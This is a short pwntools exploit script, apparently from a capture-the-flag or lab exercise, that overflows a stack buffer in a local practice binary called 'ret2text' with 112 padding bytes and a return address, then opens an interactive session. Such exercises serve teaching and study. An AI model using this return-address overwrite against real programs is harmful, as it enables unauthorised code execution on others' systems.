from pwn import *
context.log_level = 'debug'

p = process('./ret2text')
p.sendline(b'A' * 112 + p32(0x0804863a))
p.interactive()
